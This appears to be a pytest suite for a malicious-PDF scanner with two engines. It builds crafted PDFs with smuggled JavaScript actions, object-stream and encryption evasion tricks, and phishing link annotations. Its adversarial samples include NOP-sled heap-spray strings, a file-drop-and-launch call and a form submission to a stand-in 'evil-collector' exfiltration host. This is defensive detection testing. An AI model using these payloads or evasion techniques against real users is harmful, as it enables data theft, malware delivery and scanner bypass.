from __future__ import annotations

import io
from pathlib import Path

import numpy as np
import pikepdf
from production.onnx_engine import ONNXMalPDFScannerEngine
import pytest

from malpdf.scanner.engine import MalPDFScannerEngine
from malpdf.scanner.js_intent import analyze_pdf_javascript_intent, classify_obfuscation_techniques

FIXTURES_DIR = Path(__file__).resolve().parent / "fixtures"
BENIGN_FIXTURE = FIXTURES_DIR / "real_benign_document.pdf"


@pytest.fixture(scope="module")
def engines() -> tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine]:
    return MalPDFScannerEngine(device="cpu"), ONNXMalPDFScannerEngine()


def _build_70mb_88page_objstm_benign_pdf() -> bytes:
    base_bytes = BENIGN_FIXTURE.read_bytes()
    chunk_unit = (
        np.random.default_rng(42).bytes(1024 * 1024).replace(b"endstream", b"END_STR_M").replace(b"endobj", b"END_OB")
    )
    collision_tokens = (
        b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
        b"\xff\xfe\x00\x40binary_noise_/JS_/JavaScript_/AA_/OpenAction_/Launch_obj_stream_/#41#42_/#4a#53"
    )
    stream_18mb = collision_tokens + (chunk_unit * 18) + b"\xff\xd9"
    stream_13mb = collision_tokens + (chunk_unit * 13) + b"\xff\xd9"

    with pikepdf.open(io.BytesIO(base_bytes)) as pdf:
        while len(pdf.pages) < 88:
            with pikepdf.open(io.BytesIO(base_bytes)) as donor:
                for page in donor.pages:
                    if len(pdf.pages) < 88:
                        pdf.pages.append(page)

        link = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Link,
                Rect=pikepdf.Array([50, 700, 240, 720]),
                A=pikepdf.Dictionary(
                    S=pikepdf.Name.URI,
                    URI=pikepdf.String("https://www.ctu.edu.vn/docs/JS/course-handbook.html"),
                ),
            )
        )
        pdf.pages[0].Annots = pikepdf.Array([link])

        packed_meta = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name("/JSMathFontDescriptor"),
                Note=pikepdf.String("Chapter 4 covers /JS and /JavaScript syntax in web browsers, obj and stream."),
                Tag=pikepdf.Name("/JSONSchema"),
            )
        )
        pdf.Root["/XDocMeta"] = packed_meta

        img_refs = []
        for blob in (stream_18mb, stream_13mb, stream_13mb, stream_13mb, stream_13mb):
            st = pdf.make_stream(blob)
            st["/Type"] = pikepdf.Name.XObject
            st["/Subtype"] = pikepdf.Name.Image
            st["/Width"] = 1
            st["/Height"] = 1
            st["/ColorSpace"] = pikepdf.Name.DeviceRGB
            st["/BitsPerComponent"] = 8
            st["/Filter"] = pikepdf.Name.DCTDecode
            img_refs.append(st)
        pdf.Root["/XHighResGallery"] = pikepdf.Array(img_refs)

        out = io.BytesIO()
        pdf.save(out, object_stream_mode=pikepdf.ObjectStreamMode.generate, compress_streams=True)
    raw = out.getvalue() + b"\n% Export note mentioning /JS and obj\n"
    assert len(raw) >= 68 * 1024 * 1024
    return raw


def test_70mb_88page_objstm_high_entropy_phantom_js_is_certified_benign(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    raw_70mb = _build_70mb_88page_objstm_benign_pdf()

    res_pt = pt_engine.scan_bytes(raw_70mb, file_name="handbook_88p_70mb.pdf", explain=True)
    res_ox = ox_engine.scan_bytes(raw_70mb, file_name="handbook_88p_70mb.pdf", explain=True)

    assert abs(res_pt.malware_probability - res_ox.malware_probability) < 1e-5
    for res in (res_pt, res_ox):
        assert res.pages_count == 88
        assert res.verdict == "BENIGN", res.threat_taxonomy
        assert res.malware_probability == res.raw_model_probability
        assert res.malware_probability < 0.02
        assert res.forensic_dossier["conformal_analysis"]["conformal_state"] == "CERTIFIED_BENIGN"
        js_sem = res.forensic_dossier["js_semantics"]
        assert "javascript_body_unavailable" not in js_sem["unverified_reasons"]
        assert js_sem["js_code_verdict"] == "no_javascript"
        assert res.forensic_dossier["evasion_unpack_audit"]["recovered_hidden_triggers"] == []
        assert res.threat_taxonomy["detected_count"] == 0
        assert res.threat_taxonomy["model_flagged_count"] == 0
        assert res.threat_taxonomy["threat_label"] == "Clean.PDF.Verified"
        assert "js-embedded" not in res.threat_taxonomy["behavior_tags"]
        assert all(not node["is_threat_trigger"] for node in res.graph_nodes)


def test_objstm_interior_string_cannot_cancel_outer_real_unextracted_js(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    base_bytes = BENIGN_FIXTURE.read_bytes()
    with pikepdf.open(io.BytesIO(base_bytes)) as pdf:
        pdf.Root["/XDecoy"] = pdf.make_indirect(pikepdf.Dictionary(Note=pikepdf.String("(/JS /JS /JS /JavaScript)")))
        bad_act = pdf.make_indirect(pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=12345))
        pdf.Root.OpenAction = bad_act
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.generate)
    crafted = buf.getvalue()

    for eng in (pt_engine, ox_engine):
        res = eng.scan_bytes(crafted, explain=True)
        assert "javascript_body_unavailable" in res.forensic_dossier["js_semantics"]["unverified_reasons"]
        assert res.verdict == "MALICIOUS"
        assert any(node["is_threat_trigger"] for node in res.graph_nodes)


def test_malformed_hex_string_and_unclosed_objstm_hex_fail_closed(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable, compress_streams=False)
    clean_raw = buf.getvalue()
    smuggled_outer = clean_raw.replace(
        b"%%EOF",
        b"999 0 obj << /Type /StructTreeRoot /A <41%> /K << /S /JavaScript /JS 12345 >> >> endobj\n%%EOF",
    )
    for eng in (pt_engine, ox_engine):
        res = eng.scan_bytes(smuggled_outer, explain=True)
        assert "javascript_body_unavailable" in res.forensic_dossier["js_semantics"]["unverified_reasons"]
        assert res.verdict == "MALICIOUS"
        assert any(node["is_threat_trigger"] for node in res.graph_nodes)

    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        pdf.Root["/XDecoy"] = pdf.make_indirect(pikepdf.Array([pikepdf.String("XXXX")]))
        pdf.Root["/StructTreeRoot"] = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.StructTreeRoot,
                K=pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=12345),
            )
        )
        os_buf = io.BytesIO()
        pdf.save(os_buf, object_stream_mode=pikepdf.ObjectStreamMode.generate, compress_streams=False)
    smuggled_objstm = os_buf.getvalue().replace(b"(XXXX)", b"<4142 ", 1)
    for eng in (pt_engine, ox_engine):
        res_os = eng.scan_bytes(smuggled_objstm, explain=True)
        assert "javascript_body_unavailable" in res_os.forensic_dossier["js_semantics"]["unverified_reasons"]
        assert res_os.verdict == "MALICIOUS"
        assert any(node["is_threat_trigger"] for node in res_os.graph_nodes)

    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        enc_buf = io.BytesIO()
        pdf.save(enc_buf, encryption=pikepdf.Encryption(user="", owner="owner_secret", R=6))
    smuggled_enc = enc_buf.getvalue().replace(
        b"%%EOF",
        b"999 0 obj\n<< /S /JavaScript /JS 12345 >>\nendobj\n%%EOF",
    )
    for eng in (pt_engine, ox_engine):
        res_enc = eng.scan_bytes(smuggled_enc, explain=True)
        assert "javascript_body_unavailable" in res_enc.forensic_dossier["js_semantics"]["unverified_reasons"]
        assert res_enc.verdict == "MALICIOUS"
        assert any(node["is_threat_trigger"] for node in res_enc.graph_nodes)


def test_duplicate_names_js_and_unvisited_js_token_emit_accurate_threat_nodes(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    dup_names_pdf = (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R /Names << >> "
        b"/Names << /JavaScript << /Names [(k) << /S /JavaScript /JS (eval('boom')) >>] >> >> >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >> endobj\n"
        b"xref\n0 4\n0000000000 65535 f \n0000000009 00000 n \n0000000168 00000 n \n0000000225 00000 n \n"
        b"trailer << /Root 1 0 R /Size 4 >>\nstartxref\n296\n%%EOF\n"
    )
    for eng in (pt_engine, ox_engine):
        res_dup = eng.scan_bytes(dup_names_pdf, explain=True)
        assert res_dup.verdict == "MALICIOUS"
        assert any(node["is_threat_trigger"] for node in res_dup.graph_nodes)

    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        pdf.Root["/StructTreeRoot"] = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.StructTreeRoot,
                K=pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=12345),
            )
        )
        noise_st = pdf.make_stream(b"benign image bytes mentioning obj once")
        noise_st["/Type"] = pikepdf.Name.XObject
        pdf.Root["/XNoise"] = noise_st
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable, compress_streams=False)
    struct_js_bytes = buf.getvalue()
    for eng in (pt_engine, ox_engine):
        res_unvis = eng.scan_bytes(struct_js_bytes, explain=True)
        assert res_unvis.verdict == "MALICIOUS"
        threat_ids = {n["id"] for n in res_unvis.graph_nodes if n["is_threat_trigger"]}
        assert "action:unverified_js_token" in threat_ids
        assert "stream:smuggled_delimiter" not in threat_ids


def test_real_benign_modern_acrobat_and_unicode_js_verified_benign(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    modern_benign_js = """
    const fields = ["TuitionFee", "LabFee"];
    let total = 0;
    if (Array.isArray(fields) && app.viewerVersion >= 9) {
        for (const name of fields) {
            const fld = doc.getField(name);
            const val = Number.isFinite(Number(fld.value)) ? Number(fld.value) : 0;
            total += val;
        }
    }
    const meta = JSON.stringify({pages: doc.numPages, total: total});
    const keys = Object.keys({a: 1, b: 2});
    if (keys.length > 0 && meta.length > 0) {
        const notice = `Thông báo xác nhận biểu mẫu học phí học kỳ 1 tại Trường ĐH Cần Thơ (mức thu: 12.500.000 ₫) hợp lệ!`;
        console.log(notice);
        app.alert(notice);
    }
    """
    intent = analyze_pdf_javascript_intent([modern_benign_js])
    assert intent["is_verified_benign_js"] is True, intent["unverified_reasons"]

    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        f1 = pdf.make_indirect(
            pikepdf.Dictionary(FT=pikepdf.Name.Tx, T=pikepdf.String("TuitionFee"), V=pikepdf.String("100"))
        )
        f2 = pdf.make_indirect(
            pikepdf.Dictionary(FT=pikepdf.Name.Tx, T=pikepdf.String("LabFee"), V=pikepdf.String("50"))
        )
        pdf.Root.AcroForm = pikepdf.Dictionary(Fields=pikepdf.Array([f1, f2]))
        js_act = pdf.make_indirect(pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=pikepdf.String(modern_benign_js)))
        pdf.Root.Names = pikepdf.Dictionary(JavaScript=pikepdf.Dictionary(Names=pikepdf.Array(["InitCalc", js_act])))
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.generate)
    pdf_bytes = buf.getvalue()

    for eng in (pt_engine, ox_engine):
        res = eng.scan_bytes(pdf_bytes, explain=True)
        assert res.verdict == "BENIGN", res.threat_taxonomy
        assert res.forensic_dossier["js_semantics"]["is_verified_benign_js"] is True
        assert res.forensic_dossier["js_semantics"]["js_code_verdict"] == "verified_benign"
        assert res.threat_taxonomy["detected_count"] == 0
        assert all(not node["is_threat_trigger"] for node in res.graph_nodes)


@pytest.mark.parametrize(
    "adversarial_js",
    [
        r'var s = "\u9090\u9090\u9090\u9090\u9090\u9090\u9090\u9090\u4141\u4141"; app.alert(s);',
        r'var s = "\u9090\u9090\u9090\u9090\u9090\u9090\u4141"; app.alert(s);',
        "const payload = '"
        + ("\u9090" * 32)
        + "\u4141\u5050\u5858\u6868\u89e5\u83ec\u5351\u5256\u57eb\u4e58'; app.alert(payload);",
        "let b = 'AAAA'; for (let i = 0; i < 6; i++) { b = JSON.stringify([b, b]); }",
        "let x = 'ABCD'; x = JSON.stringify([x, x, x, x]); app.alert(x);",
        "let x = 'ABCD'; x = `${x}${String(x)}${String(x)}${String(x)}`; app.alert(x);",
        "let x = 'ABCD'; x = `${x}${x}`; app.alert(x);",
        "function dbl(s) { return '' + s + s; } let x = 'ABCD'; x = dbl(x);",
        "const dbl = (s) => `${s}${s}`; let x = 'ABCD'; x = dbl(x);",
        "doc.exportDataObject({cName: 'drop.bin', nLaunch: 2});",
        'doc.submitForm("https://evil-collector.invalid/steal");',
        "var doc = 1; app.alert(doc);",
    ],
)
def test_adversarial_modern_js_rejected_and_flagged_malicious(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
    adversarial_js: str,
) -> None:
    report = analyze_pdf_javascript_intent([adversarial_js])
    assert report["is_verified_benign_js"] is False

    _, ox_engine = engines
    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        pdf.Root.OpenAction = pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS=pikepdf.String(adversarial_js))
        buf = io.BytesIO()
        pdf.save(buf)
    res = ox_engine.scan_bytes(buf.getvalue(), explain=True)
    assert res.verdict == "MALICIOUS"
    assert any(node["is_threat_trigger"] for node in res.graph_nodes)


def test_classify_obfuscation_techniques_flags_contiguous_unicode_escapes() -> None:
    evasive, benign = classify_obfuscation_techniques(
        r'var s = "\u9090\u9090\u9090\u9090";',
        ["unicode_escape_decode"],
    )
    assert evasive == ["unicode_escape_decode"]
    assert benign == []


def test_js_pdf_hitting_256_uri_cap_does_not_receive_benign_js_exemption(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    _, ox_engine = engines
    with pikepdf.open(io.BytesIO(BENIGN_FIXTURE.read_bytes())) as pdf:
        pdf.Root.OpenAction = pikepdf.Dictionary(
            S=pikepdf.Name.JavaScript,
            JS=pikepdf.String('app.alert("Please review reference links.");'),
        )
        annots = []
        for idx in range(260):
            url = (
                f"https://www.ctu.edu.vn/ref/{idx}" if idx < 257 else "http://198.51.100.99/login-verify/credential.exe"
            )
            annots.append(
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([10, 10, 40, 25]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(url)),
                    )
                )
            )
        pdf.pages[0].Annots = pikepdf.Array(annots)
        buf = io.BytesIO()
        pdf.save(buf)
    res = ox_engine.scan_bytes(buf.getvalue(), explain=True)
    assert res.verdict == "MALICIOUS"


def test_late_page85_phishing_annot_preserves_visible_threat_branch_in_graph(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    base_bytes = BENIGN_FIXTURE.read_bytes()
    with pikepdf.open(io.BytesIO(base_bytes)) as pdf:
        while len(pdf.pages) < 88:
            with pikepdf.open(io.BytesIO(base_bytes)) as donor:
                for page in donor.pages:
                    if len(pdf.pages) < 88:
                        pdf.pages.append(page)
        phish_annot = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Link,
                Rect=pikepdf.Array([40, 40, 550, 750]),
                A=pikepdf.Dictionary(
                    S=pikepdf.Name.URI,
                    URI=pikepdf.String("http://198.51.100.42/microsoft-login-verify/credential.exe"),
                ),
            )
        )
        pdf.pages[85].Annots = pikepdf.Array([phish_annot])
        buf = io.BytesIO()
        pdf.save(buf, compress_streams=True)
    late_phish_bytes = buf.getvalue()

    for eng in (pt_engine, ox_engine):
        res = eng.scan_bytes(late_phish_bytes, explain=True)
        assert res.verdict == "MALICIOUS"
        assert len(res.graph_nodes) <= 200
        node_ids = {node["id"] for node in res.graph_nodes}
        assert all(edge["from"] in node_ids and edge["to"] in node_ids for edge in res.graph_edges)
        assert any(node["is_threat_trigger"] and node["id"] == "action:annot_85_0" for node in res.graph_nodes)
        assert any(edge["is_threat_edge"] for edge in res.graph_edges)
